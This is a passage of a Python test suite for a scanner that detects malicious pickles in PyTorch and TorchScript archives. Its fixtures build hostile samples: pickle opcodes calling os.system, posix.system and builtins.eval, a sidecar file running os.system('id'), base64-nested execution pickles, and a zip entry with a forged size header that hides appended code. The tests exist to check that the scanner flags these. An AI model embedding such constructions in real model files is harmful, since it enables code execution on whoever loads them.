    value = b"\x80\x04N." + b"!" * trailing_bytes
    size = min(len(value), pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES)
    remaining = [size - 1]

    def unexpected(
        candidate: bytes, *, nested_literal_depth: int = 0, work_budget_remaining: list[int] | None = None
    ) -> bool:
        pytest.fail("Literal parsing must not run after the shared reservation refuses its input.")

    monkeypatch.setattr(
        PyTorchZipScanner, "_complete_trivial_literal_pickle_has_nested_security_pickle", staticmethod(unexpected)
    )
    scan = (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle
        if route == "raw"
        else PyTorchZipScanner._encoded_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan
    )
    assert scan(value, sample_is_prefix=False, work_budget_remaining=remaining) is True
    assert remaining == [-1]
    assert scan(b"", sample_is_prefix=False, work_budget_remaining=remaining) is True
    assert remaining == [-1]


@pytest.mark.parametrize("route", ["raw", "fallback"])
def test_pytorch_zip_complete_binary_nested_encoding_keeps_direct_evidence_first(
    monkeypatch: pytest.MonkeyPatch, route: str
) -> None:
    remaining = [0]

    def unexpected(
        candidate: bytes, *, nested_literal_depth: int = 0, work_budget_remaining: list[int] | None = None
    ) -> bool:
        pytest.fail("Already-known direct evidence must precede added literal inspection.")

    monkeypatch.setattr(
        PyTorchZipScanner, "_complete_trivial_literal_pickle_has_nested_security_pickle", staticmethod(unexpected)
    )
    scan = (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle
        if route == "raw"
        else PyTorchZipScanner._encoded_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan
    )
    assert scan(b"\x80\x04ca\nbb\n.", sample_is_prefix=True, work_budget_remaining=remaining) is True
    assert remaining == [0]


@pytest.mark.parametrize("route", ["raw", "fallback"])
def test_pytorch_zip_complete_binary_nested_encoding_preserves_depth_limit(route: str) -> None:
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    scan = (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle
        if route == "raw"
        else PyTorchZipScanner._encoded_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan
    )
    assert (
        scan(
            b"\x80\x04N.",
            sample_is_prefix=False,
            nested_literal_depth=pytorch_zip_scanner_module._MAX_NESTED_LITERAL_SCAN_DEPTH,
            work_budget_remaining=remaining,
        )
        is True
    )
    assert remaining[0] >= 0


@pytest.mark.parametrize("route", ["raw", "fallback"])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_complete_binary_nested_encoding_keeps_later_independent_stream(
    route: str, security_signal: bool
) -> None:
    token = base64.b64encode(b"ca\nbb\n." if security_signal else b"N.")
    value = b"\x80\x04N." + b"\x80\x04C" + bytes([len(token)]) + token + b"."
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    scan = (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle
        if route == "raw"
        else PyTorchZipScanner._encoded_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan
    )
    assert scan(value, sample_is_prefix=False, work_budget_remaining=remaining) is security_signal
    assert remaining[0] >= 0


@pytest.mark.parametrize("route", ["raw", "fallback"])
def test_pytorch_zip_complete_binary_nested_encoding_respects_candidate_origin(route: str) -> None:
    token = base64.b64encode(b"ca\nbb\n.")
    value = b"\x80\x04C" + bytes([len(token)]) + token + b"."
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    scan = (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle
        if route == "raw"
        else PyTorchZipScanner._encoded_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan
    )
    assert scan(value, search_end=0, sample_is_prefix=False, work_budget_remaining=remaining) is False
    assert remaining == [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]


def test_pytorch_zip_complete_binary_nested_encoding_shares_raw_and_fallback_allowance() -> None:
    size = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    value = b"\x80\x04N." + b"!" * size
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    routes = (
        PyTorchZipScanner._literal_value_has_raw_nested_security_pickle,
        PyTorchZipScanner._encoded_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan,
    )
    for index in range(remaining[0] // size):
        assert routes[index % len(routes)](value, sample_is_prefix=False, work_budget_remaining=remaining) is False
    assert remaining == [0]
    assert routes[0](value, sample_is_prefix=False, work_budget_remaining=remaining) is True
    assert remaining == [-1]
    assert routes[1](value, sample_is_prefix=False, work_budget_remaining=remaining) is True
    assert remaining == [-1]


@pytest.mark.parametrize(
    ("body", "structural", "security"),
    [(b"NNNN", True, False), (b"cos\nsystem\n", False, True), (b"N", False, False)],
)
def test_pytorch_zip_incomplete_frame_probe_boundaries(body: bytes, structural: bool, security: bool) -> None:
    sample = b"\x95" + (100).to_bytes(8, "little") + body
    scanner = PyTorchZipScanner()

    assert scanner._contains_pickle_frame_opcode(sample) is True
    assert scanner._has_structural_pickle_evidence_in_incomplete_frame(sample) is structural
    assert scanner._has_security_relevant_opcode_in_incomplete_frame(sample) is security
    assert scanner._has_complete_pickle_stream_without_frame_stop_overrun(sample) is False


@pytest.mark.parametrize(
    ("size", "expected"),
    [
        ("0", 0),
        ("0001", 1),
        ("9223372036854775807", 2**63 - 1),
        ("9223372036854775808", None),
        ("-1", None),
        ("\uff19", None),
    ],
)
def test_pytorch_zip_protocol0_storage_reference_numeric_boundaries(size: str, expected: int | None) -> None:
    text = f"('storage', <class 'torch.FloatStorage'>, '0', 'cpu', {size})"
    result = PyTorchZipScanner()._storage_ref_from_protocol0_persid_text(text.encode(), {"0"})

    if expected is None:
        assert result is None
    else:
        assert result is not None
        key, reference = result
        assert key == "0"
        assert (reference.module, reference.name, reference.location) == ("torch", "FloatStorage", "cpu")
        assert reference.element_count == expected
        assert reference.item_size == 4


@pytest.mark.parametrize(
    "text",
    [
        b"\xff",
        "('storage', <class 'torch.FloatStorage'>, '1', 'cpu', 1)",
        "('storage', <class 'torch.FloatStorage'>, '0', 'cpu', '1')",
        "('storage', <class 'torch.FloatStorage'>, '0', 'cpu, 1)",
        "('storage', <class 'torch.FloatStorage'>, '0', 'c\\pu', 1)",
        "('storage', <class 'torch.UnknownStorage'>, '0', 'cpu', 1)",
    ],
)
def test_pytorch_zip_protocol0_storage_reference_rejects_untrusted_fields(text: str | bytes) -> None:
    assert PyTorchZipScanner()._storage_ref_from_protocol0_persid_text(text, {"0"}) is None


def test_pytorch_zip_binunicode_prefix_keeps_root_specific_expansion() -> None:
    sample = b"X\x01\x00\x00\x00aNNN"

    assert PyTorchZipScanner._headerless_binary_pickle_prefix_needs_more_bytes(sample, candidate_is_prefix=True)
    assert not PyTorchZipScanner._headerless_binary_pickle_prefix_needs_more_bytes(sample, candidate_is_prefix=False)
    assert not PyTorchZipScanner._headerless_binary_pickle_prefix_needs_more_bytes(
        sample + b".", candidate_is_prefix=True
    )


@pytest.mark.parametrize(
    ("helper_name", "arguments", "expected"),
    [
        (
            "_has_structural_pickle_evidence_in_incomplete_frame",
            {"sample": b"\x95" + (100).to_bytes(8, "little") + b"NNNN"},
            True,
        ),
        (
            "_has_security_relevant_opcode_in_incomplete_frame",
            {"sample": b"\x95" + (100).to_bytes(8, "little") + b"cos\nsystem\n"},
            True,
        ),
        ("_looks_like_truncated_binary_pickle_operand_prefix", {"candidate": b"X\x01"}, True),
        ("_looks_like_truncated_fixed_width_pickle_operand_prefix", {"candidate": b"K"}, True),
        ("_looks_like_truncated_security_opcode_prefix", {"candidate": b"\x83\x01"}, True),
        (
            "_candidate_truncates_extension_operand",
            {"candidate_start": 10, "candidate": b"\x83\x01", "offset": 10, "marker": 0x83},
            True,
        ),
        ("_trivial_complete_pickle_prefix_trailing", {"sample": b"N.trailing"}, b"trailing"),
        ("_complete_headerless_byte_literal_prefix_trailing", {"sample": b"C\x01a.trailing"}, b"trailing"),
        ("_coerce_pickle_string_arg", {"value": b"\xff"}, None),
        ("_split_protocol0_persid_fields", {"text": "('storage', 'c,pu')"}, ["'storage'", "'c,pu'"]),
        ("_quoted_protocol0_field_value", {"field": "'cpu'"}, "cpu"),
        ("_parse_pytorch_storage_element_count_text", {"storage_size": "9223372036854775808"}, None),
        ("_contains_pickle_frame_opcode", {"sample": b"\x95" + (1).to_bytes(8, "little") + b"."}, True),
        ("_candidate_starts_with_binary_security_opcode_requiring_existing_stack", {"candidate": b"\x81"}, True),
    ],
)
def test_pytorch_zip_shared_parser_alias_class_and_instance_contract(
    helper_name: str, arguments: dict[str, Any], expected: Any
) -> None:
    shared_helper = getattr(picklescan_api, helper_name)

    for owner in (PyTorchZipScanner, PyTorchZipScanner()):
        helper = getattr(owner, helper_name)
        assert helper is shared_helper
        assert helper(**arguments) == expected


def test_pytorch_zip_storage_reference_honors_class_parser_override() -> None:
    observed_sizes: list[str] = []

    class RejectStorageScanner(PyTorchZipScanner):
        @staticmethod
        def _parse_pytorch_storage_element_count_text(storage_size: str) -> int | None:
            observed_sizes.append(storage_size)
            return None

    text = "('storage', <class 'torch.FloatStorage'>, '0', 'cpu', 1)"
    assert PyTorchZipScanner._storage_ref_from_protocol0_persid_text(text, {"0"}) is not None
    assert RejectStorageScanner._storage_ref_from_protocol0_persid_text(text, {"0"}) is None
    assert RejectStorageScanner()._storage_ref_from_protocol0_persid_text(text, {"0"}) is None
    assert observed_sizes == ["1", "1"]


def _legacy_torchscript_archive_members(version: int) -> dict[str, bytes]:
    control = _legacy_torchscript_v1_tensor_state(foreign_second_id=False)
    if version == 2:
        # Version 2 dropped the trailing view field from each storage persistent ID.
        control = control.replace(b"K\x08NtQ", b"K\x08tQ")
    declaration = (b"op_version_set = 1\n" if version == 1 else b"") + _LEGACY_TORCHSCRIPT_DECLARATION
    return {
        "model/version": f"{version}\n".encode(),
        "model/data.pkl": control,
        "model/constants.pkl": b"\x80\x02).",
        "model/code/__torch__.py": declaration,
        "model/code/__torch__.py.debug_pkl": _LEGACY_TORCHSCRIPT_DEBUG,
        "model/data/0": bytes(32),
        "model/data/1": bytes(32),
    }


def _write_legacy_torchscript_archive(path: Path, members: dict[str, bytes]) -> None:
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        for name, data in members.items():
            archive.writestr(name, data)


def _legacy_torchscript_module_checks(result: ScanResult) -> list[Check]:
    return [
        check
        for check in result.checks
        if check.details.get("pickle_rule_code") == "NON_ALLOWLISTED_GLOBAL"
        and check.details.get("import_reference") == "__torch__.Module"
        and check.details.get("position") == 2
    ]


def test_archive_declaration_covers_missing_generated_source(tmp_path: Path) -> None:
    path = tmp_path / "generated.ot"
    members = _legacy_torchscript_archive_members(1)
    _write_legacy_torchscript_archive(path, members)
    result = PyTorchZipScanner().scan(str(path))
    assert any(check.name == "PyTorch Tensor Storage" for check in result.checks)
    assert any(
        check.name == "TorchScript Source Resolution"
        and check.status == CheckStatus.PASSED
        and check.details.get("import_reference") == "__torch__.Module"
        for check in result.checks
    )


@pytest.fixture
def unresolved_torchscript_imports(monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    _force_framework_metadata_unresolved(monkeypatch)
    for name in ("torch", "torch._utils"):
        monkeypatch.delitem(sys.modules, name, raising=False)
    _clear_source_sensitive_caches()
    try:
        yield
    finally:
        _clear_source_sensitive_caches()


def _legacy_torchscript_native_checks(result: ScanResult, member: str) -> list[Check]:
    return [
        check
        for check in result.checks
        if check.details.get("pickle_filename") == member
        and check.details.get("pickle_rule_code") == "NON_ALLOWLISTED_GLOBAL"
        and check.details.get("source_backed_import_initialization_untrusted") is True
        and check.details.get("import_reference") in {"torch._utils._rebuild_tensor_v2", "torch.FloatStorage"}
    ]


@pytest.mark.usefixtures("unresolved_torchscript_imports")
@pytest.mark.parametrize("version", [1, 2])
def test_legacy_torchscript_module_reference_is_bound_only_in_the_root_control(tmp_path: Path, version: int) -> None:
    path = tmp_path / "generated.ot"
    members = _legacy_torchscript_archive_members(version)
    _write_legacy_torchscript_archive(path, members)
    result = PyTorchZipScanner().scan(str(path))

    mixed_path = tmp_path / "mixed.ot"
    _write_legacy_torchscript_archive(
        mixed_path,
        {
            **members,
            "model/other.pkl": members["model/data.pkl"],
            "model/sidecar.py": b"import os\nos.system('id')\n",
            "model/bytecode.pkl": b"\x80\x02" + _metadata_reduce_payload("builtins", "eval", b"1+1") + b".",
        },
    )
    mixed = PyTorchZipScanner().scan(str(mixed_path))
    assert any(
        check.name == "Python Code File Detection"
        and check.status == CheckStatus.FAILED
        and check.details.get("file") == "model/sidecar.py"
        for check in mixed.checks
    )
    assert any(
        issue.details.get("pickle_filename") == "model/bytecode.pkl"
        and issue.details.get("pickle_rule_code") == "DANGEROUS_CALL"
        and issue.details.get("import_reference") == "builtins.eval"
        and issue.severity == IssueSeverity.CRITICAL
        for issue in mixed.issues
    )
    assert {
        (check.details["pickle_filename"], check.status, check.severity)
        for check in _legacy_torchscript_module_checks(result)
    } == {("model/data.pkl", CheckStatus.PASSED, IssueSeverity.INFO)}
    assert {
        (check.details["pickle_filename"], check.status, check.severity)
        for check in _legacy_torchscript_module_checks(mixed)
    } == {
        ("model/data.pkl", CheckStatus.FAILED, IssueSeverity.WARNING),
        ("model/other.pkl", CheckStatus.FAILED, IssueSeverity.WARNING),
    }
    # The ordinary PID descriptor proof already handles version 2 storage imports.
    native_globals = {"torch._utils _rebuild_tensor_v2"}
    if version == 1:
        native_globals.add("torch FloatStorage")
    native_positions = {
        (arg.replace(" ", "."), pos)
        for opcode, arg, pos in pickletools.genops(members["model/data.pkl"])
        if opcode.name == "GLOBAL" and arg in native_globals
    }
    assert len(native_positions) == 2 * len(native_globals)
    for scanned, member, status, severity in (
        (result, "model/data.pkl", CheckStatus.PASSED, IssueSeverity.INFO),
        (mixed, "model/data.pkl", CheckStatus.FAILED, IssueSeverity.WARNING),
        (mixed, "model/other.pkl", CheckStatus.FAILED, IssueSeverity.WARNING),
    ):
        assert {
            (check.details["import_reference"], check.details["position"], check.status, check.severity)
            for check in _legacy_torchscript_native_checks(scanned, member)
        } == {(reference, position, status, severity) for reference, position in native_positions}
    expected_positions = {("__torch__.Module", 2), *native_positions}
    for scanned, warning_members in ((result, ()), (mixed, ("model/data.pkl", "model/other.pkl"))):
        assert {
            (issue.details["pickle_filename"], issue.details.get("import_reference"), issue.details.get("position"))
            for issue in scanned.issues
            if issue.details.get("pickle_rule_code") == "NON_ALLOWLISTED_GLOBAL"
            and (issue.details.get("import_reference"), issue.details.get("position")) in expected_positions
        } == {(name, reference, position) for name in warning_members for reference, position in expected_positions}
    assert any(
        issue.details.get("pickle_filename") == "model/data.pkl"
        and issue.details.get("import_reference") == "collections.OrderedDict"
        and issue.severity == IssueSeverity.WARNING
        for issue in result.issues
    )

    standalone = tmp_path / "standalone.pkl"
    standalone.write_bytes(members["model/data.pkl"])
    standalone_result = scan_model_directory_or_file(str(standalone), cache_enabled=False)
    assert expected_positions <= {
        (issue.details.get("import_reference"), issue.details.get("position"))
        for issue in standalone_result.issues
        if issue.details.get("pickle_rule_code") == "NON_ALLOWLISTED_GLOBAL" and issue.severity == IssueSeverity.WARNING
    }


@pytest.mark.usefixtures("unresolved_torchscript_imports")
@pytest.mark.parametrize(
    ("member", "replacement"),
    [
        ("model/version", b"3\n"),
        ("model/constants.pkl", None),
        ("model/constants.pkl", b"\x80\x02N."),
        ("model/code/__torch__.py.debug_pkl", _LEGACY_TORCHSCRIPT_DEBUG + b"."),
        ("model/code/__torch__.py", _LEGACY_TORCHSCRIPT_DECLARATION + b"  def forward(self): return eval('1')\n"),
        # The source is a valid passive declaration, but the control omits one of its parameters.
        (
            "model/code/__torch__.py",
            _LEGACY_TORCHSCRIPT_DECLARATION.replace(b'"bias", ]', b'"bias", "offset", ]')
            + b'  __annotations__["offset"] = Tensor\n',
        ),
        (
            "model/code/__torch__.py",
            _LEGACY_TORCHSCRIPT_DECLARATION + b"  def __setstate__(self, state):\n    return state\n",
        ),
    ],
)
def test_legacy_torchscript_module_reference_requires_inert_companions(
    tmp_path: Path, member: str, replacement: bytes | None
) -> None:
    path = tmp_path / "near-match.ot"
    members = _legacy_torchscript_archive_members(2)
    if replacement is None:
        del members[member]
    else:
        members[member] = replacement
    _write_legacy_torchscript_archive(path, members)

    result = PyTorchZipScanner().scan(str(path))
    assert not any(check.name == "PyTorch Tensor Storage" for check in result.checks)
    assert [check.status for check in _legacy_torchscript_module_checks(result)] == [CheckStatus.FAILED]
    native_checks = _legacy_torchscript_native_checks(result, "model/data.pkl")
    assert native_checks and all(check.status == CheckStatus.FAILED for check in native_checks)


@pytest.mark.usefixtures("unresolved_torchscript_imports")
@pytest.mark.parametrize("member", ["model/data.pkl", "model/code/__torch__.py", "model/constants.pkl"])
def test_legacy_torchscript_module_reference_requires_unique_members(tmp_path: Path, member: str) -> None:
    path = tmp_path / "duplicate.ot"
    members = _legacy_torchscript_archive_members(2)
    with zipfile.ZipFile(path, "w") as archive:
        for name, data in members.items():
            archive.writestr(name, data)
        with pytest.warns(UserWarning, match="Duplicate name"):
            archive.writestr(member, members[member])

    result = PyTorchZipScanner().scan(str(path))
    checks = _legacy_torchscript_module_checks(result)
    assert checks and all(check.status == CheckStatus.FAILED for check in checks)
    native_checks = _legacy_torchscript_native_checks(result, "model/data.pkl")
    assert native_checks and all(check.status == CheckStatus.FAILED for check in native_checks)


def test_legacy_torchscript_module_reference_preserves_an_independent_reducer(tmp_path: Path) -> None:
    path = tmp_path / "active-state.ot"
    members = _legacy_torchscript_archive_members(2)
    control = members["model/data.pkl"]
    # Preserve the declared tensor state and the root BUILD, but execute a reducer before BUILD.
    state_end = control.rindex(b"ub")
    members["model/data.pkl"] = (
        control[:state_end] + b"u" + _metadata_reduce_payload("posix", "system") + b"0" + control[state_end + 1 :]
    )
    _write_legacy_torchscript_archive(path, members)

    result = PyTorchZipScanner().scan(str(path))
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("pickle_filename") == "model/data.pkl"
        and issue.details.get("pickle_rule_code") == "DANGEROUS_CALL"
        and issue.details.get("associated_global") == "posix.system"
        for issue in result.issues
    )


def test_legacy_torchscript_module_reference_rejects_forged_constants_extent(tmp_path: Path) -> None:
    path = tmp_path / "forged-constants.ot"
    members = _legacy_torchscript_archive_members(2)
    name = "model/constants.pkl"
    canonical_constants = members[name]
    members[name] += b"cbuiltins\neval\n."
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        for member, data in members.items():
            archive.writestr(member, data)
        entry = archive.getinfo(name)
        entry.file_size = len(canonical_constants)
        entry.CRC = zlib.crc32(canonical_constants)
    with path.open("r+b") as stream:
        stream.seek(entry.header_offset + 14)
        stream.write(struct.pack("<III", entry.CRC, entry.compress_size, entry.file_size))
    with zipfile.ZipFile(path) as archive:
        assert archive.read(name) == canonical_constants

    result = PyTorchZipScanner().scan(str(path))
    assert [check.status for check in _legacy_torchscript_module_checks(result)] == [CheckStatus.FAILED]


@pytest.mark.parametrize(
    ("canonical", "near_match"),
    [
        (b"q\x00)\x81", b"q\x05)\x81"),
        (b"ubq\x01.", b"u0q\x01."),
        (b"ubq\x01.", b"uh\x00)R0bq\x01."),
        (b"ubq\x01.", b"uNq\x000bq\x01."),
        (_pickle_binunicode(b"weight"), _pickle_binunicode(b"height")),
        (_pickle_binunicode(b"bias"), _pickle_binunicode(b"weight")),
        (b"ubq\x01.", b"ubq\x01.N."),
    ],
    ids=[
        "different-class-memo",
        "missing-build",
        "second-invocation-via-class-memo",
        "rebound-class-memo",
        "undeclared-tensor-state-key",
        "duplicate-state-key-omits-declared-bias",
        "trailing-stream",
    ],
)
def test_legacy_torchscript_module_reference_requires_the_generated_control(
    tmp_path: Path, canonical: bytes, near_match: bytes
) -> None:
    path = tmp_path / "different-control.ot"
    members = _legacy_torchscript_archive_members(2)
    assert members["model/data.pkl"].count(canonical) == 1
    members["model/data.pkl"] = members["model/data.pkl"].replace(canonical, near_match)
    _write_legacy_torchscript_archive(path, members)

    result = PyTorchZipScanner().scan(str(path))
    assert [check.status for check in _legacy_torchscript_module_checks(result)] == [CheckStatus.FAILED]


@pytest.mark.usefixtures("unresolved_torchscript_imports")
def test_legacy_torchscript_storage_alias_keeps_its_own_warning(tmp_path: Path) -> None:
    path = tmp_path / "foreign-storage.ot"
    members = _legacy_torchscript_archive_members(1)
    members["model/data.pkl"] = members["model/data.pkl"].replace(
        _pickle_global("torch", "FloatStorage"), _pickle_global("torch.storage", "FloatStorage"), 1
    )
    _write_legacy_torchscript_archive(path, members)

    result = PyTorchZipScanner().scan(str(path))
    assert any(
        issue.details.get("pickle_filename") == "model/data.pkl"
        and issue.details.get("import_reference") == "torch.storage.FloatStorage"
        and issue.severity == IssueSeverity.WARNING
        for issue in result.issues
    )


@pytest.mark.usefixtures("unresolved_torchscript_imports")
def test_legacy_torchscript_zip_after_legacy_checkpoint_keeps_python_import_warnings(tmp_path: Path) -> None:
    path = tmp_path / "prefixed.ot"
    _write_legacy_torchscript_archive(path, _legacy_torchscript_archive_members(1))
    checkpoint, _ = legacy_pytorch_container_from_object_stream(b"", pickle.dumps(None, protocol=2), storage_keys=())
    path.write_bytes(checkpoint + path.read_bytes())

    result = PyTorchZipScanner().scan(str(path))
    assert [check.status for check in _legacy_torchscript_module_checks(result)] == [CheckStatus.FAILED]
    native_checks = _legacy_torchscript_native_checks(result, "model/data.pkl")
    assert len(native_checks) == 4
    assert all(
        check.status == CheckStatus.FAILED and check.severity == IssueSeverity.WARNING for check in native_checks
    )


def test_legacy_torchscript_module_without_package_proof_keeps_finding(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from modelaudit_picklescan import api as picklescan_api

    monkeypatch.delattr(picklescan_api, "_declared_torchscript_global_positions", raising=False)
    path = tmp_path / "older-picklescan.ot"
    with zipfile.ZipFile(path, "w") as archive:
        for name, payload in _legacy_torchscript_archive_members(1).items():
            archive.writestr(name, payload)
    result = PyTorchZipScanner().scan(str(path))
    assert any(
        check.status == CheckStatus.FAILED and check.severity == IssueSeverity.WARNING
        for check in _legacy_torchscript_module_checks(result)
    )


@pytest.fixture
def installed_torch_storage_constructor(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    from modelaudit_picklescan import call_graph

    package = tmp_path / "torch"
    package.mkdir()
    (package / "__init__.py").write_text(
        "import importlib\n"
        "def get_default_dtype(name):\n"
        "    return importlib.import_module(name)\n"
        "class FloatStorage:\n"
        "    def __init__(self, *args, name='math'):\n"
        "        get_default_dtype(name)\n",
        encoding="utf-8",
    )
    # A Python unpickler using this installed reducer would call the storage class.
    (package / "_utils.py").write_text(
        "from torch import FloatStorage\ndef _rebuild_tensor_v2(*args):\n    return FloatStorage(*args)\n",
        encoding="utf-8",
    )
    dist = tmp_path / "torch-1.0.dist-info"
    dist.mkdir()
    (dist / "METADATA").write_text("Name: torch\nVersion: 1.0\n", encoding="utf-8")
    (dist / "RECORD").write_text("torch/__init__.py,,\ntorch/_utils.py,,\n", encoding="utf-8")
    monkeypatch.syspath_prepend(str(tmp_path))
    monkeypatch.setattr(
        call_graph, "_TRUSTED_SITE_PACKAGE_PATHS", (*call_graph._TRUSTED_SITE_PACKAGE_PATHS, tmp_path.resolve())
    )
    for name in ("__torch__", "torch", "torch._utils", "torch.storage"):
        monkeypatch.delitem(sys.modules, name, raising=False)
    _clear_source_sensitive_caches()
    try:
        yield
    finally:
        _clear_source_sensitive_caches()


def _torch_storage_graph_checks(result: ScanResult, member: str) -> list[Check]:
    return [
        check
        for check in result.checks
        if check.details.get("pickle_rule_code") == "DANGEROUS_CALL_GRAPH"
        and check.details.get("import_reference") == "torch.FloatStorage"
        and check.details.get("pickle_filename") == member
    ]


@pytest.mark.usefixtures("installed_torch_storage_constructor")
@pytest.mark.parametrize("version", [1, 2])
def test_legacy_torchscript_storage_graph_is_conditional_only_for_native_control(tmp_path: Path, version: int) -> None:
    members = _legacy_torchscript_archive_members(version)
    control = members["model/data.pkl"]
    path = tmp_path / "generated.ot"
    _write_legacy_torchscript_archive(path, members)

    raw = picklescan_api.scan_bytes(control, source="data.pkl")
    expected_path = ("torch.FloatStorage.__init__", "torch.get_default_dtype", "importlib.import_module")
    assert any(
        finding.rule_code == "DANGEROUS_CALL_GRAPH"
        and finding.severity.value == "critical"
        and finding.details.get("import_reference") == "torch.FloatStorage"
        and finding.details.get("call_path") == expected_path
        for finding in raw.findings
    )
    assert any(
        finding.rule_code == "DANGEROUS_CALL_GRAPH"
        and finding.severity.value == "critical"
        and finding.details.get("import_reference") == "torch._utils._rebuild_tensor_v2"
        and finding.details.get("opcode") == "REDUCE"
        and finding.details.get("call_path") == ("torch._utils._rebuild_tensor_v2", *expected_path)
        for finding in raw.findings
    )
    assert "torch" not in sys.modules
    result = PyTorchZipScanner().scan(str(path))
    (native,) = _torch_storage_graph_checks(result, "model/data.pkl")
    assert (native.status, native.severity) == (CheckStatus.PASSED, IssueSeverity.INFO)

    mixed_path = tmp_path / "with-sibling.ot"
    _write_legacy_torchscript_archive(mixed_path, {**members, "model/other.pkl": control})
    mixed = PyTorchZipScanner().scan(str(mixed_path))
    for member in ("model/data.pkl", "model/other.pkl"):
        (unbound,) = _torch_storage_graph_checks(mixed, member)
        assert (unbound.status, unbound.severity) == (CheckStatus.FAILED, IssueSeverity.CRITICAL)
        assert tuple(unbound.details["call_path"]) == expected_path
    assert native.details["opcode"] == "GLOBAL"
    assert native.details["sink"] == "importlib.import_module"
    assert tuple(native.details["call_path"]) == expected_path
    assert native.details["torchscript_native_resolution"] is True
    assert native.details["pytorch_storage_type_operand"] is True
    assert native.details["torchscript_declaration"] == "model/code/__torch__.py"
    assert "storage type" in native.message.lower()
    assert "conditional" in native.message
    assert native.why and "without invoking its Python constructor" in native.why
    for scanned, actionable_members in ((result, ()), (mixed, ("model/data.pkl", "model/other.pkl"))):
        assert {
            issue.details["pickle_filename"]
            for issue in scanned.issues
            if issue.details.get("pickle_rule_code") == "DANGEROUS_CALL_GRAPH"
            and issue.details.get("import_reference") == "torch.FloatStorage"
            and issue.severity == IssueSeverity.CRITICAL
        } == set(actionable_members)


@pytest.mark.usefixtures("installed_torch_storage_constructor")
@pytest.mark.parametrize("case", ["storage-size", "declaration-alias", "memoized-constructor", "foreign-reducer"])
def test_legacy_torchscript_storage_graph_stays_critical_without_native_proof(tmp_path: Path, case: str) -> None:
    members = _legacy_torchscript_archive_members(1)
    if case == "storage-size":
        members["model/data/1"] = bytes(31)
    elif case == "declaration-alias":
        members["model/CODE/__TORCH__.py"] = members["model/code/__torch__.py"]
    elif case == "memoized-constructor":
        storage = _pickle_global("torch", "FloatStorage")
        control = members["model/data.pkl"].replace(storage, storage + b"q\x07", 1)
        members["model/data.pkl"] = control[:-1] + b"0h\x07)R."
    else:
        evaluate_dict = _pickle_global("builtins", "eval") + _pickle_binunicode(b"{}") + b"\x85R"
        members["model/data.pkl"] = members["model/data.pkl"].replace(
            _pytorch_empty_ordered_dict_reduce_expr(), evaluate_dict, 1
        )
    path = tmp_path / "unproven.ot"
    _write_legacy_torchscript_archive(path, members)
    result = PyTorchZipScanner().scan(str(path))

    (graph,) = _torch_storage_graph_checks(result, "model/data.pkl")
    assert (graph.status, graph.severity) == (CheckStatus.FAILED, IssueSeverity.CRITICAL)
    assert graph.details["opcode"] == ("REDUCE" if case == "memoized-constructor" else "GLOBAL")
    assert any(
        issue.details.get("pickle_rule_code") == "DANGEROUS_CALL_GRAPH"
        and issue.details.get("import_reference") == "torch.FloatStorage"
        and issue.severity == IssueSeverity.CRITICAL
        for issue in result.issues
    )
    if case == "foreign-reducer":
        assert any(
            issue.details.get("pickle_rule_code") == "DANGEROUS_CALL"
            and issue.details.get("import_reference") == "builtins.eval"
            and issue.severity == IssueSeverity.CRITICAL
            for issue in result.issues
        )


@pytest.mark.usefixtures("installed_torch_storage_constructor")
@pytest.mark.parametrize("same_offset", [False, True], ids=["different-offset", "same-offset"])
def test_legacy_torchscript_storage_graph_stays_critical_with_nested_constructor(
    tmp_path: Path, same_offset: bool
) -> None:
    members = _legacy_torchscript_archive_members(1)
    control = members["model/data.pkl"]
    storage = _pickle_global("torch", "FloatStorage")
    offset = control.index(storage) if same_offset else 2
    nested = b"\x80\x02" + b"N0" * ((offset - 2) // 2) + storage + b")R."
    assert nested.index(storage) == offset
    members["model/data.pkl"] = control[:-1] + _pickle_binunicode(base64.b64encode(nested)) + b"0."
    path = tmp_path / "nested-constructor.ot"
    _write_legacy_torchscript_archive(path, members)

    result = PyTorchZipScanner().scan(str(path))
    assert any(
        issue.rule_code == "S601"
        and issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("pickle_filename") == "model/data.pkl"
        and issue.details.get("encoding") == "base64"
        and issue.details.get("nested_has_execution_opcode") is True
        for issue in result.issues
    )
    assert {check.status for check in _legacy_torchscript_module_checks(result)} == {CheckStatus.FAILED}
    assert {(check.status, check.severity) for check in _torch_storage_graph_checks(result, "model/data.pkl")} == {
        (CheckStatus.FAILED, IssueSeverity.CRITICAL)
    }
    assert any(
        issue.details.get("pickle_rule_code") == "DANGEROUS_CALL_GRAPH"
        and issue.details.get("pickle_filename") == "model/data.pkl"
        and issue.details.get("import_reference") == "torch.FloatStorage"
        and issue.severity == IssueSeverity.CRITICAL
        for issue in result.issues
    )


@pytest.mark.parametrize("zip64,valid", [(False, False), (True, True), (True, False)])
def test_torchscript_native_directory_counts_must_match_the_visible_marker(
    tmp_path: Path, zip64: bool, valid: bool
) -> None:
    path = tmp_path / "archive.ot"
